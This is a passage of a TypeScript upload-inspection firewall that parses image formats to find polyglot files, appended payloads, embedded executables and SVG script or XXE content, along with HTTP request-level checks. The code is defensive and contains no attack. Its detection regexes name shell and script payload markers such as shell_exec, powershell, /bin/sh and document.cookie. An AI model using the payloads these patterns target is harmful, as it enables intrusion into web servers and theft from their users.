const SCRIPT_TEXT = /(?:<\?php|<\?=|<script|javascript:|vbscript:|data:text\/html|on\w+\s*=|eval\s*\(|base64_decode|shell_exec|passthru\s*\(|system\s*\(|powershell|cmd\.exe|\/bin\/(?:sh|bash)|document\.cookie|fetch\s*\(|XMLHttpRequest|WebSocket\s*\()/i;

function crc32(bytes: Uint8Array): number {
  let table = (crc32 as any)._t as number[] | undefined;
  if (!table) {
    table = [];
    for (let n = 0; n < 256; n++) {
      let c = n;
      for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
      table[n] = c >>> 0;
    }
    (crc32 as any)._t = table;
  }
  let crc = 0xffffffff;
  for (const b of bytes) crc = table[(crc ^ b) & 0xff] ^ (crc >>> 8);
  return (crc ^ 0xffffffff) >>> 0;
}
const u32be = (b: Uint8Array, o: number) =>
  ((b[o] << 24) | (b[o + 1] << 16) | (b[o + 2] << 8) | b[o + 3]) >>> 0;
const u16be = (b: Uint8Array, o: number) => (b[o] << 8) | b[o + 1];
const u32le = (b: Uint8Array, o: number) =>
  (b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)) >>> 0;
const u16le = (b: Uint8Array, o: number) => b[o] | (b[o + 1] << 8);
const latin = (b: Uint8Array, o = 0, n?: number) =>
  Buffer.from(b.subarray(o, n === undefined ? undefined : o + n)).toString("latin1");

function detectImageFormat(b: Uint8Array): string | undefined {
  if (b.length >= 8 && [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]
    .every((v, i) => b[i] === v)) return "png";
  if (b.length >= 3 && b[0] === 0xff && b[1] === 0xd8 && b[2] === 0xff) return "jpeg";
  if (b.length >= 6 && /^GIF8[79]a$/.test(latin(b, 0, 6))) return "gif";
  if (b.length >= 12 && latin(b, 0, 4) === "RIFF" && latin(b, 8, 4) === "WEBP") return "webp";
  if (b.length >= 2 && latin(b, 0, 2) === "BM") return "bmp";
  if (b.length >= 12 && latin(b, 4, 4) === "ftyp" &&
      /^(?:avif|avis|heic|heix|hevc|mif1|msf1)/.test(latin(b, 8, 4))) {
    return latin(b, 8, 4).startsWith("av") ? "avif" : "heic";
  }
  if (b.length >= 4 && ((b[0] === 0x49 && b[1] === 0x49 && b[2] === 0x2a && b[3] === 0) ||
      (b[0] === 0x4d && b[1] === 0x4d && b[2] === 0 && b[3] === 0x2a))) return "tiff";
  const head = latin(b, 0, Math.min(b.length, 1024)).trimStart().toLowerCase();
  if (head.startsWith("<svg") || (head.startsWith("<?xml") && head.includes("<svg"))) return "svg";
  return undefined;
}

// B3 signatures searched in metadata/trailing text, never in compressed
// pixel data (random bytes there would false-positive).
function payloadSignatures(text: string, where: string): string[] {
  const out: string[] = [];
  if (SCRIPT_TEXT.test(text)) out.push("script/code pattern in " + where);
  if (text.includes("PK\x03\x04") || text.includes("PK\x05\x06")) {
    out.push("embedded ZIP archive in " + where);
  }
  if (text.includes("Rar!\x1a\x07") || text.includes("7z\xbc\xaf\x27\x1c") ||
      text.includes("\x1f\x8b\x08") || text.includes("\xfd7zXZ\x00")) {
    out.push("embedded compressed archive in " + where);
  }
  if (text.includes("\x7fELF") || /(?:^|[\0\r\n])MZ[\x90\0]/.test(text) ||
      text.includes("\xfe\xed\xfa\xce") || text.includes("\xcf\xfa\xed\xfe")) {
    out.push("embedded executable in " + where);
  }
  if (/(?:^|[\r\n])#!\//.test(text)) out.push("embedded shell script in " + where);
  return out;
}

function parsePng(b: Uint8Array): ImageParse {
  const reasons: string[] = [], metadata: string[] = [];
  let metaText = "", width: number | undefined, height: number | undefined;
  let off = 8, seenIhdr = false, seenIdat = false, seenIend = false, chunks = 0;
  while (off < b.length) {
    if (off + 12 > b.length) { reasons.push("truncated PNG chunk"); break; }
    const len = u32be(b, off), type = latin(b, off + 4, 4);
    if (!/^[A-Za-z]{4}$/.test(type) || off + 12 + len > b.length) {
      reasons.push("malformed PNG chunk " + JSON.stringify(type)); break;
    }
    const data = b.subarray(off + 8, off + 8 + len);
    if (crc32(b.subarray(off + 4, off + 8 + len)) !== u32be(b, off + 8 + len)) {
      reasons.push("PNG chunk CRC mismatch (" + type + ")");
    }
    if (chunks === 0 && type !== "IHDR") reasons.push("PNG does not start with IHDR");
    if (type === "IHDR") {
      if (seenIhdr) reasons.push("duplicate PNG IHDR");
      seenIhdr = true;
      if (len >= 8) { width = u32be(data, 0); height = u32be(data, 4); }
    } else if (type === "IDAT") seenIdat = true;
    else if (type === "IEND") {
      seenIend = true;
      if (off + 12 + len !== b.length) {
        reasons.push("data appended after PNG IEND (polyglot/backdoor carrier)");
        metaText += latin(b, off + 12 + len);
      }
      off = b.length; break;
    } else if (["tEXt", "zTXt", "iTXt", "eXIf", "tIME", "pHYs"].includes(type)) {
      metadata.push(type);
      if (type !== "zTXt" && type !== "eXIf") metaText += latin(data) + "\n";
      else metaText += latin(data.subarray(0, Math.min(data.length, 4096))) + "\n";
    } else if (type[0] === type[0].toUpperCase() &&
        !["PLTE", "IDAT", "IEND", "IHDR"].includes(type)) {
      reasons.push("unknown critical PNG chunk " + type);
    } else if (type[0] === type[0].toLowerCase() &&
        !["tRNS", "cHRM", "gAMA", "iCCP", "sBIT", "sRGB", "bKGD", "hIST",
          "sPLT", "sCAL", "oFFs", "pCAL", "fRAc", "gIFg", "gIFt", "gIFx",
          "sTER", "dSIG", "acTL", "fcTL", "fdAT"].includes(type)) {
      metadata.push("private:" + type);
      metaText += latin(data.subarray(0, Math.min(data.length, 8192))) + "\n";
    }
    chunks++;
    if (chunks > 10000) { reasons.push("excessive PNG chunk count"); break; }
    off += 12 + len;
  }
  if (!seenIhdr) reasons.push("PNG missing IHDR");
  if (!seenIdat && !b.length) reasons.push("PNG missing image data");
  if (!seenIend) reasons.push("PNG missing IEND (truncated or disguised)");
  return { format: "png", width, height, reasons, metadata, metadataText: metaText };
}

function parseJpeg(b: Uint8Array): ImageParse {
  const reasons: string[] = [], metadata: string[] = [];
  let metaText = "", width: number | undefined, height: number | undefined;
  let off = 2, seenSof = false, seenSos = false, seenEoi = false, segments = 0;
  while (off < b.length) {
    if (b[off] !== 0xff) { reasons.push("malformed JPEG marker stream"); break; }
    let marker = b[off + 1];
    while (marker === 0xff && off + 2 < b.length) { off++; marker = b[off + 1]; }
    if (marker === 0xd9) { // EOI
      seenEoi = true;
      if (off + 2 !== b.length) {
        reasons.push("data appended after JPEG EOI (polyglot/backdoor carrier)");
        metaText += latin(b, off + 2);
      }
      break;
    }
    if (marker === 0xd8) { reasons.push("second JPEG SOI inside file (polyglot)"); break; }
    if (marker >= 0xd0 && marker <= 0xd7 || marker === 0x01) { off += 2; continue; }
    if (off + 4 > b.length) { reasons.push("truncated JPEG segment"); break; }
    const len = u16be(b, off + 2);
    if (len < 2 || off + 2 + len > b.length) {
      reasons.push("malformed JPEG segment length"); break;
    }
    const data = b.subarray(off + 4, off + 2 + len);
    if (marker >= 0xc0 && marker <= 0xcf && ![0xc4, 0xc8, 0xcc].includes(marker)) {
      seenSof = true;
      if (data.length >= 5) { height = u16be(data, 1); width = u16be(data, 3); }
    } else if (marker === 0xfe) { metadata.push("COM"); metaText += latin(data) + "\n"; }
    else if (marker >= 0xe0 && marker <= 0xef) {
      const tag = latin(data, 0, Math.min(data.length, 16));
      metadata.push("APP" + (marker - 0xe0) + (tag.startsWith("Exif") ? ":EXIF" :
        tag.includes("xmp") || tag.includes("XMP") ? ":XMP" : ""));
      metaText += latin(data.subarray(0, Math.min(data.length, 8192))) + "\n";
    } else if (marker === 0xda) { // SOS: entropy data until EOI
      seenSos = true;
      let i = off + 2 + len, found = -1;
      while (i < b.length - 1) {
        if (b[i] === 0xff && b[i + 1] !== 0x00 && !(b[i + 1] >= 0xd0 && b[i + 1] <= 0xd7)) {
          found = i; break;
        }
        i++;
      }
      if (found < 0) { reasons.push("JPEG scan data never ends (no EOI)"); break; }
      off = found; continue;
    }
    segments++;
    if (segments > 1000) { reasons.push("excessive JPEG segment count"); break; }
    off += 2 + len;
  }
  if (!seenSof) reasons.push("JPEG missing frame header (SOF)");
  if (!seenSos) reasons.push("JPEG missing scan data (SOS)");
  if (!seenEoi && !reasons.some((r) => r.includes("EOI"))) {
    reasons.push("JPEG missing EOI (truncated or disguised)");
  }
  return { format: "jpeg", width, height, reasons, metadata, metadataText: metaText };
}

function parseGif(b: Uint8Array): ImageParse {
  const reasons: string[] = [], metadata: string[] = [];
  let metaText = "";
  const width = b.length >= 8 ? u16le(b, 6) : undefined;
  const height = b.length >= 10 ? u16le(b, 8) : undefined;
  let off = 13;
  if (b.length < 14) return { format: "gif", width, height,
    reasons: ["truncated GIF header"], metadata, metadataText: "" };
  if (b[10] & 0x80) off += 3 * 2 ** ((b[10] & 0x07) + 1);
  const subBlocks = (start: number): { end: number; text: string } => {
    let i = start, text = "";
    while (i < b.length) {
      const size = b[i];
      if (size === 0) return { end: i + 1, text };
      if (i + 1 + size > b.length) return { end: b.length, text };
      text += latin(b, i + 1, size);
      i += 1 + size;
    }
    return { end: b.length, text };
  };
  let seenImage = false, seenTrailer = false, blocks = 0;
  while (off < b.length) {
    const kind = b[off];
    if (kind === 0x3b) {
      seenTrailer = true;
      if (off + 1 !== b.length) {
        reasons.push("data appended after GIF trailer (polyglot/backdoor carrier)");
        metaText += latin(b, off + 1);
      }
      break;
    } else if (kind === 0x21) { // extension
      const label = b[off + 1];
      if (label === 0xfe) metadata.push("comment");
      else if (label === 0x01) metadata.push("plain-text");
      else if (label === 0xff) metadata.push("application");
      const { end, text } = subBlocks(off + 2);
      if (label !== 0xf9) metaText += text + "\n";
      off = end;
    } else if (kind === 0x2c) { // image descriptor
      seenImage = true;
      if (off + 10 > b.length) { reasons.push("truncated GIF image block"); break; }
      const packed = b[off + 9];
      let i = off + 10;
      if (packed & 0x80) i += 3 * 2 ** ((packed & 0x07) + 1);
      i++; // LZW minimum code size
      off = subBlocks(i).end;
    } else { reasons.push("malformed GIF block stream"); break; }
    if (++blocks > 100000) { reasons.push("excessive GIF block count"); break; }
  }
  if (!seenImage) reasons.push("GIF has no image block");
  if (!seenTrailer) reasons.push("GIF missing trailer (truncated or disguised)");
  return { format: "gif", width, height, reasons, metadata, metadataText: metaText };
}

function parseWebp(b: Uint8Array): ImageParse {
  const reasons: string[] = [], metadata: string[] = [];
  let metaText = "", width: number | undefined, height: number | undefined;
  if (u32le(b, 4) !== b.length - 8) {
    reasons.push("WebP RIFF size does not match file size (appended/truncated data)");
  }
  let off = 12, seenImage = false;
  while (off + 8 <= b.length) {
    const type = latin(b, off, 4), size = u32le(b, off + 4);
    if (off + 8 + size > b.length) { reasons.push("malformed WebP chunk " + type); break; }
    const data = b.subarray(off + 8, off + 8 + size);
    if (type === "VP8X" && data.length >= 10) {
      width = 1 + (data[4] | (data[5] << 8) | (data[6] << 16));
      height = 1 + (data[7] | (data[8] << 8) | (data[9] << 16));
    } else if (type === "VP8 " && data.length >= 10) {
      seenImage = true;
      width = u16le(data, 6) & 0x3fff; height = u16le(data, 8) & 0x3fff;
    } else if (type === "VP8L" && data.length >= 5) {
      seenImage = true;
      const bits = u32le(data, 1);
      width = 1 + (bits & 0x3fff); height = 1 + ((bits >> 14) & 0x3fff);
    } else if (["EXIF", "XMP "].includes(type)) {
      metadata.push(type.trim());
      metaText += latin(data.subarray(0, Math.min(data.length, 8192))) + "\n";
    } else if (!["VP8X", "ANIM", "ANMF", "ALPH", "ICCP"].includes(type)) {
      metadata.push("unknown:" + type);
      metaText += latin(data.subarray(0, Math.min(data.length, 8192))) + "\n";
    }
    if (type === "ANMF") seenImage = true;
    off += 8 + size + (size % 2);
  }
  if (off !== b.length && !reasons.length) {
    reasons.push("WebP chunk walk does not end at EOF (trailing data)");
    if (off < b.length) metaText += latin(b, off);
  }
  if (!seenImage && width === undefined) reasons.push("WebP has no image chunk");
  return { format: "webp", width, height, reasons, metadata, metadataText: metaText };
}

function parseBmp(b: Uint8Array): ImageParse {
  const reasons: string[] = [];
  const declared = b.length >= 6 ? u32le(b, 2) : 0;
  if (declared !== b.length) {
    reasons.push("BMP declared size does not match file size (appended/truncated data)");
  }
  const width = b.length >= 22 ? Math.abs(u32le(b, 18) | 0) : undefined;
  const height = b.length >= 26 ? Math.abs(u32le(b, 22) | 0) : undefined;
  return { format: "bmp", width, height, reasons, metadata: [], metadataText: "" };
}

function parseSvg(b: Uint8Array): ImageParse {
  const text = Buffer.from(b).toString("utf8");
  const reasons: string[] = [];
  if (/<script|<foreignObject|<iframe|<object|<embed|<form/i.test(text)) {
    reasons.push("active content element in SVG");
  }
  if (/\bon\w+\s*=|j\s*a\s*v\s*a\s*s\s*c\s*r\s*i\s*p\s*t\s*:|vbscript:|data:text\/html/i.test(text)) {
    reasons.push("event handler / script URL in SVG");
  }
  if (/<!ENTITY|<!DOCTYPE[^>]*(?:SYSTEM|PUBLIC)/i.test(text)) {
    reasons.push("external entity / DOCTYPE in SVG (XXE carrier)");
  }
  if (/(?:href|xlink:href|src)\s*=\s*["']\s*(?:https?:)?\/\//i.test(text) ||
      /url\(\s*["']?\s*(?:https?:)?\/\//i.test(text) || /@import/i.test(text)) {
    reasons.push("external reference in SVG (remote payload fetch)");
  }
  if (/<\?xml-stylesheet|expression\s*\(|-moz-binding/i.test(text)) {
    reasons.push("stylesheet/binding payload in SVG");
  }
  if (/<animate|<set\b[^>]*\battributeName\s*=\s*["'](?:href|xlink:href)/i.test(text)) {
    reasons.push("SMIL animation retargeting links in SVG");
  }
  const w = /\bwidth\s*=\s*["'](\d+(?:\.\d+)?)/i.exec(text);
  const h = /\bheight\s*=\s*["'](\d+(?:\.\d+)?)/i.exec(text);
  return { format: "svg", width: w ? Number(w[1]) : undefined,
    height: h ? Number(h[1]) : undefined, reasons,
    metadata: /<metadata/i.test(text) ? ["metadata"] : [], metadataText: text };
}

export function inspectImage(bytes: Uint8Array, input: {
  filename?: string; contentType?: string; options?: ImageGuardOptions;
} = {}): ImageInspection {
  const o = input.options ?? {};
  const buf = Buffer.from(bytes);
  const sha256 = createHash("sha256").update(buf).digest("hex");
  const reasons: string[] = [], layers = new Set<string>();
  let score = 0;
  const hit = (layer: string, points: number, reason: string) => {
    layers.add(layer); score = Math.max(score, points); reasons.push(reason);
  };
  // B6 quarantine: oversize / empty fails closed before any parsing.
  if (!buf.length) hit("B6", 100, "empty image upload");
  if (buf.length > (o.maxInspectBytes ?? 10_485_760)) {
    hit("B6", 100, "image too large to inspect — refused (fail closed)");
  }
  const format = detectImageFormat(buf);
  const name = String(input.filename || "").split(/[\\/]/).pop() ?? "";
  const lower = name.toLowerCase();
  const parts = lower.split(".").filter(Boolean);
  const ext = parts.length > 1 ? parts[parts.length - 1] : "";
  const extFormat = ext === "jpg" ? "jpeg" : ext === "tif" ? "tiff" : ext;
  // B1 perimeter identity.
  if (/[\0\r\n]/.test(String(input.filename || "")) ||
      /[\u200b-\u200f\u202a-\u202e\ufeff]/.test(name)) {
    hit("B1", 90, "control/unicode disguise in image filename");
  }
  const dangerous = ["php", "phtml", "jsp", "asp", "aspx", "sh", "exe", "dll",
    "jar", "ps1", "bat", "cmd", "js", "html", "htm", "svgz", "htaccess"];
  if (parts.slice(1).some((p) => dangerous.includes(p))) {
    hit("B1", 100, "executable extension disguised in image filename");
  }
  if (/^(?:con|prn|aux|nul|com[1-9]|lpt[1-9])(?:\.|$)/.test(lower)) {
    hit("B1", 85, "Windows reserved device name as image filename");
  }
  if ([".htaccess", "web.config", "index.php", "config.php"].includes(lower)) {
    hit("B5", 100, "image upload named as a server config/entry file");
  }
  if (!format) {
    hit("B1", 100, "upload claims to be an image but content is not a known image format");
  }
  const allowed = new Set((o.allowedFormats ??
    ["png", "jpeg", "gif", "webp", "bmp", "svg"]).map((f) => f.toLowerCase()));
  if (format && !allowed.has(format)) {
    hit("B1", 90, "image format " + format + " not in allowlist");
  }
  if (format && ext && extFormat !== format) {
    hit("B1", 95, "image extension ." + ext + " does not match content (" + format + ")");
  }
  const mime = String(input.contentType || "").split(";")[0].trim().toLowerCase();
  if (format && mime && mime !== "application/octet-stream" &&
      IMAGE_MIME[format] && mime !== IMAGE_MIME[format] &&
      !(format === "bmp" && mime === "image/x-ms-bmp")) {
    hit("B1", 90, "image MIME type " + mime + " does not match content (" + format + ")");
  }
  // B2 structural integrity + B3 payload in metadata/trailing regions.
  let parsed: ImageParse = { reasons: [], metadata: [], metadataText: "" };
  if (format === "png") parsed = parsePng(buf);
  else if (format === "jpeg") parsed = parseJpeg(buf);
  else if (format === "gif") parsed = parseGif(buf);
  else if (format === "webp") parsed = parseWebp(buf);
  else if (format === "bmp") parsed = parseBmp(buf);
  else if (format === "svg") parsed = parseSvg(buf);
  else if (format) {
    hit("B2", 80, "image format " + format + " cannot be structurally verified — refused");
  }
  for (const r of parsed.reasons) hit("B2", 95, r);
  for (const r of payloadSignatures(parsed.metadataText, "image metadata/trailing data")) {
    hit("B3", 100, r);
  }
  if (o.strictMetadata && parsed.metadata.length) {
    hit("B3", 85, "image metadata carrier present (" + parsed.metadata.join(", ") +
      ") — strictMetadata is on");
  }
  const maxDim = o.maxDimension ?? 16384;
  if ((parsed.width ?? 0) > maxDim || (parsed.height ?? 0) > maxDim) {
    hit("B2", 90, "image dimensions exceed cap (decoder-bomb risk)");
  }
  if (parsed.width && parsed.height &&
      parsed.width * parsed.height > (o.maxPixels ?? 40_000_000)) {
    hit("B2", 90, "image pixel count exceeds cap (decoder-bomb risk)");
  }
  const allow = score < 80 || o.mode === "monitor";
  return { allow, score, reasons, layers: [...layers], format,
    width: parsed.width, height: parsed.height, sha256 };
}
export function imageIssues(bytes: Uint8Array, filename = "", contentType = "",
  options?: ImageGuardOptions): string[] {
  return inspectImage(bytes, { filename, contentType, options }).reasons;
}

// Raw multipart splitter: keeps part bytes intact (utf8 decoding would
// corrupt image data and blind the structural checks).
export function parseMultipartFiles(body: Uint8Array, contentType: string):
  { fieldName: string; filename: string; contentType: string; bytes: Buffer }[] {
  const boundary = /boundary=(?:"([^"]+)"|([^;\s]+))/i.exec(contentType)?.slice(1)
    .find(Boolean);
  if (!boundary) return [];
  const buf = Buffer.from(body);
  const marker = Buffer.from("--" + boundary);
  const files: { fieldName: string; filename: string; contentType: string;
    bytes: Buffer }[] = [];
  let pos = buf.indexOf(marker);
  while (pos >= 0) {
    let start = pos + marker.length;
    if (buf[start] === 0x2d && buf[start + 1] === 0x2d) break; // closing --
    if (buf[start] === 0x0d && buf[start + 1] === 0x0a) start += 2;
    else if (buf[start] === 0x0a) start += 1;
    const headerEnd = buf.indexOf("\r\n\r\n", start);
    if (headerEnd < 0) break;
    const headers = buf.subarray(start, headerEnd).toString("latin1");
    const next = buf.indexOf(marker, headerEnd + 4);
    if (next < 0) break;
    let end = next;
    if (buf[end - 2] === 0x0d && buf[end - 1] === 0x0a) end -= 2;
    const filename = /filename="([^"]*)"/i.exec(headers)?.[1] ?? "";
    if (filename) {
      files.push({
        fieldName: /name="([^"]*)"/i.exec(headers)?.[1] ?? "",
        filename,
        contentType: /content-type:\s*([^\r\n]+)/i.exec(headers)?.[1]?.trim() ?? "",
        bytes: buf.subarray(headerEnd + 4, end),
      });
    }
    pos = next;
  }
  return files;
}

const IMAGE_DESTINATION = /(?:^|\/)(?:plugins?|themes?|templates?|backup|restore|import|install|update|admin|wp-admin|wp-content)(?:\/|$)/i;

export class BackdoorImageFirewall {
  private options: ImageGuardOptions;
  private alert: Alert;
  private seen = new Map<string, { ips: Set<string>; first: number }>();
  private rejects = new Map<string, number[]>();
  private counters = { inspected: 0, allowed: 0, blocked: 0, mirrored: 0 };
  constructor(options: ImageGuardOptions = {},
    alert: Alert = (m) => console.warn("[image-guard]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counters }; }
  inspectUpload(input: { ip?: string; path?: string; filename?: string;
    contentType?: string; bytes: Uint8Array; now?: number }): ImageInspection {
    const now = input.now ?? Date.now();
    const ip = String(input.ip || "unknown").replace(/^::ffff:/, "");
    const result = inspectImage(input.bytes,
      { filename: input.filename, contentType: input.contentType, options: this.options });
    this.counters.inspected++;
    // B5 privilege/persistence destination.
    if (input.path && IMAGE_DESTINATION.test(normalizePath(input.path))) {
      result.layers.push("B5"); result.score = Math.max(result.score, 90);
      result.reasons.push("image upload aimed at a persistence destination (" +
        normalizePath(input.path) + ") — needs MFA/trusted route, not a plain upload");
    }
    // B4 mirror/behaviour: same hash mirrored in from many sources, and
    // repeat rejected uploads from one source.
    const windowMs = this.options.mirrorWindowMs ?? 3_600_000;
    let entry = this.seen.get(result.sha256);
    if (!entry || now - entry.first > windowMs) {
      entry = { ips: new Set(), first: now }; this.seen.set(result.sha256, entry);
    }
    entry.ips.add(ip);
    if (this.seen.size > 10000) { // bounded memory
      for (const [k, v] of this.seen) if (now - v.first > windowMs) this.seen.delete(k);
    }
    if (entry.ips.size >= (this.options.mirrorIpThreshold ?? 5)) {
      this.counters.mirrored++;
      result.layers.push("B4"); result.score = Math.max(result.score, 85);
      result.reasons.push("identical image mirrored from " + entry.ips.size +
        " sources in the window (possible planted trigger/backdoor copy)");
    }
    const recentRejects = (this.rejects.get(ip) ?? [])
      .filter((t) => now - t < 600_000);
    if (recentRejects.length >= (this.options.repeatRejectLimit ?? 3)) {
      result.layers.push("B4"); result.score = Math.max(result.score, 95);
      result.reasons.push("repeat rejected image uploads from this source — refused");
    }
    result.allow = result.score < 80 || this.options.mode === "monitor";
    if (!result.allow) {
      this.counters.blocked++;
      recentRejects.push(now); this.rejects.set(ip, recentRejects);
    } else this.counters.allowed++;
    // B6 accounting: hash + verdict only, never the image or filename content.
    this.alert(`IMAGE GUARD ${result.allow ? "allow" : "BLOCK"} ${result.format ?? "unknown"} ` +
      `sha256:${result.sha256.slice(0, 16)} from ${ip}` +
      (result.reasons.length ? ": " + result.reasons.join("; ") : ""));
    return result;
  }
  // Inspect every file part of a multipart body; non-image files still get
  // the classic upload checks, image-claiming parts get all six layers.
  inspectMultipart(input: { ip?: string; path?: string; body: Uint8Array;
    contentType: string; now?: number }): ImageInspection[] {
    return parseMultipartFiles(input.body, input.contentType).map((file) => {
      const claimsImage = /^image\//i.test(file.contentType) ||
        /\.(?:png|jpe?g|gif|webp|bmp|svg|avif|heic|heif|tiff?|ico)$/i.test(file.filename) ||
        detectImageFormat(file.bytes) !== undefined;
      if (!claimsImage) {
        const issues = uploadIssues(file.filename, file.contentType, file.bytes);
        return { allow: issues.length === 0 || this.options.mode === "monitor",
          score: issues.length ? 90 : 0, reasons: issues, layers: ["B1"],
          sha256: createHash("sha256").update(file.bytes).digest("hex") };
      }
      return this.inspectUpload({ ip: input.ip, path: input.path,
        filename: file.filename, contentType: file.contentType,
        bytes: file.bytes, now: input.now });
    });
  }
  // Base64 data-URI images embedded in JSON/form bodies get the same checks.
  inspectDataUris(input: { ip?: string; path?: string; text: string;
    now?: number }): ImageInspection[] {
    const out: ImageInspection[] = [];
    for (const match of String(input.text || "")
      .matchAll(/data:(image\/[a-z0-9.+-]+);base64,([A-Za-z0-9+/=]{16,})/gi)) {
      let bytes: Buffer;
      try { bytes = Buffer.from(match[2], "base64"); } catch { continue; }
      out.push(this.inspectUpload({ ip: input.ip, path: input.path,
        contentType: match[1], bytes, now: input.now }));
      if (out.length >= 20) break;
    }
    return out;
  }
}
export { BackdoorImageFirewall as ImageGuard };

export type FirewallDecision = { allow: boolean; layer: 1 | 2 | 3 | 4; score: number;
  reasons: string[]; status?: number };
export type DoubleFirewallOptions = {
  allowedMethods?: string[]; allowedHosts?: string[];
  blockedNetworks?: string[]; trustedNetworks?: string[];
  maxConcurrentPerIp?: number; maxConcurrentTotal?: number;
  maxQueryParams?: number; honeytokens?: string[];
  layer2BlockScore?: number; mode?: "enforce" | "monitor";
  imageGuard?: ImageGuardOptions;
};

export class DoubleFirewall {
  private options: DoubleFirewallOptions;
  private alert: Alert;
  readonly imageGuard: BackdoorImageFirewall;
  private concurrent = new Map<string, number>();
  private concurrentTotal = 0;
  constructor(options: DoubleFirewallOptions = {},
    alert: Alert = (m) => console.warn("[firewall]", m)) {
    this.options = options; this.alert = alert;
    this.imageGuard = new BackdoorImageFirewall(
      { mode: options.mode, ...(options.imageGuard ?? {}) }, alert);
  }
  private trusted(ip: string): boolean {
    return (this.options.trustedNetworks ?? []).some((c) => ipInCidr(ip, c));
  }
  // Layer 1 — edge/network/protocol firewall. Runs before anything else.
  layer1(input: { ip: string; method?: string; url?: string; host?: string;
    headers?: Record<string, string | string[] | undefined>;
    rawHeaders?: string[] }): FirewallDecision {
    const reasons: string[] = [];
    let score = 0, status = 403;
    const ip = String(input.ip || "unknown").replace(/^::ffff:/, "");
    const method = String(input.method || "GET").toUpperCase();
    const url = String(input.url || "/");
    const headers = input.headers ?? {};
    const allowedMethods = this.options.allowedMethods ??
      ["GET", "HEAD", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"];
    if ((this.options.blockedNetworks ?? []).some((c) => ipInCidr(ip, c))) {
      reasons.push("blocked network"); score = 100;
    }
    if (["TRACE", "CONNECT"].includes(method) || !allowedMethods.includes(method)) {
      reasons.push("method not allowed: " + method); score = Math.max(score, 80); status = 405;
    }
    if (/^https?:\/\//i.test(url) || url.startsWith("//")) {
      reasons.push("absolute/proxy-style URL"); score = Math.max(score, 70); status = 400;
    }
    if (/[\0\r\n]/.test(url)) { reasons.push("control character in URL"); score = Math.max(score, 90); status = 400; }
    if (url.length > 8192) { reasons.push("URL too long"); score = Math.max(score, 60); status = 414; }
    const query = url.split("?")[1] ?? "";
    if (query && query.split("&").filter(Boolean).length > (this.options.maxQueryParams ?? 100)) {
      reasons.push("excessive query parameters"); score = Math.max(score, 60); status = 400;
    }
    const host = String(input.host ?? headers.host ?? "").toLowerCase();
    const allowedHosts = new Set((this.options.allowedHosts ?? []).map((h) => h.toLowerCase()));
    if (/[\s@]/.test(host) || (allowedHosts.size > 0 && !allowedHosts.has(host))) {
      reasons.push("unexpected Host header"); score = Math.max(score, 70); status = 400;
    }
    if (Object.keys(headers).length > 100 ||
        String(headers.cookie ?? "").length > 16_384) {
      reasons.push("headers too large"); score = Math.max(score, 60); status = 431;
    }
    if (headers["content-length"] !== undefined &&
        headers["transfer-encoding"] !== undefined) {
      reasons.push("ambiguous body framing (smuggling risk)"); score = Math.max(score, 95); status = 400;
    }
    const declared = headers["content-length"];
    if (declared !== undefined && !/^\d+$/.test(String(declared).trim())) {
      reasons.push("invalid Content-Length"); score = Math.max(score, 90); status = 400;
    }
    // Duplicate Host / Content-Length headers are a smuggling classic.
    if (input.rawHeaders) {
      const counts = new Map<string, number>();
      for (let i = 0; i < input.rawHeaders.length; i += 2) {
        const name = String(input.rawHeaders[i]).toLowerCase();
        counts.set(name, (counts.get(name) ?? 0) + 1);
      }
      for (const name of ["host", "content-length"]) {
        if ((counts.get(name) ?? 0) > 1) {
          reasons.push("duplicate " + name + " header"); score = Math.max(score, 95); status = 400;
        }
      }
    }
    for (const [name, value] of Object.entries(headers)) {
      if (/[\0\r\n]/.test(name) || /[\0\r\n]/.test(String(value ?? ""))) {
        reasons.push("control character in header"); score = Math.max(score, 90); status = 400; break;
      }
    }
    const allow = score < 60 || this.options.mode === "monitor" ||
      (this.trusted(ip) && score < 95);
    if (!allow) this.alert(`FIREWALL L1 blocked ${method} from ${ip}: ${reasons.join("; ")}`);
    return { allow, layer: 1, score, reasons, status: allow ? undefined : status };
  }
  // Concurrency caps (slow-loris / connection-flood defence). Call release()
  // when the response finishes.
  acquire(ip: string): boolean {
    const clean = String(ip || "unknown").replace(/^::ffff:/, "");
    const perIp = this.options.maxConcurrentPerIp ?? 32;
    const total = this.options.maxConcurrentTotal ?? 512;
    if (!this.trusted(clean) &&
        ((this.concurrent.get(clean) ?? 0) >= perIp || this.concurrentTotal >= total)) {
      this.alert(`FIREWALL L1 concurrency cap hit by ${clean}`);
      return false;
    }
    this.concurrent.set(clean, (this.concurrent.get(clean) ?? 0) + 1);
    this.concurrentTotal++;
    return true;
  }
  release(ip: string): void {
    const clean = String(ip || "unknown").replace(/^::ffff:/, "");
    const next = Math.max(0, (this.concurrent.get(clean) ?? 0) - 1);
    if (next) this.concurrent.set(clean, next); else this.concurrent.delete(clean);
    this.concurrentTotal = Math.max(0, this.concurrentTotal - 1);
  }
  // Layer 2 — application/WAF firewall. Runs on inspected bodies; a request
  // must pass BOTH layers, so an L1 bypass still faces L2 and vice versa.
  layer2(input: { ip?: string; path?: string; body?: string;
    rawBody?: Uint8Array;
    contentType?: string; query?: string }): FirewallDecision {
    const body = String(input.body ?? "");
    const reasons: string[] = [];
    let score = 0;
    const payload = inspectPayload(body);
    score += payload.score; reasons.push(...payload.reasons);
    // Honeytokens: decoy secrets you plant where only an attacker who has
    // already broken in would find them. Any use = block + alert. The token
    // value itself is never logged.
    const haystack = body + "\n" + String(input.query ?? "");
    for (const token of this.options.honeytokens ?? []) {
      if (token && token.length >= 12 && haystack.includes(token)) {
        score = 100; reasons.push("honeytoken used — possible prior breach");
        break;
      }
    }
    // Upload checks. With raw bytes, multipart parts and base64 data-URI
    // images go through the six-layer Backdoor Image Firewall (B1-B6);
    // text-only callers keep the filename checks.
    if (input.rawBody && /multipart\/form-data/i.test(input.contentType ?? "")) {
      for (const result of this.imageGuard.inspectMultipart(
          { ip: input.ip, path: input.path, body: input.rawBody,
            contentType: input.contentType ?? "" })) {
        if (!result.allow) { score = Math.max(score, result.score);
          reasons.push(...result.reasons.map((r) => "image guard: " + r)); }
        else if (result.reasons.length) {
          reasons.push(...result.reasons.map((r) => "image guard (monitor): " + r));
        }
      }
    } else {
      for (const match of body.matchAll(/filename="([^"]{1,255})"/gi)) {
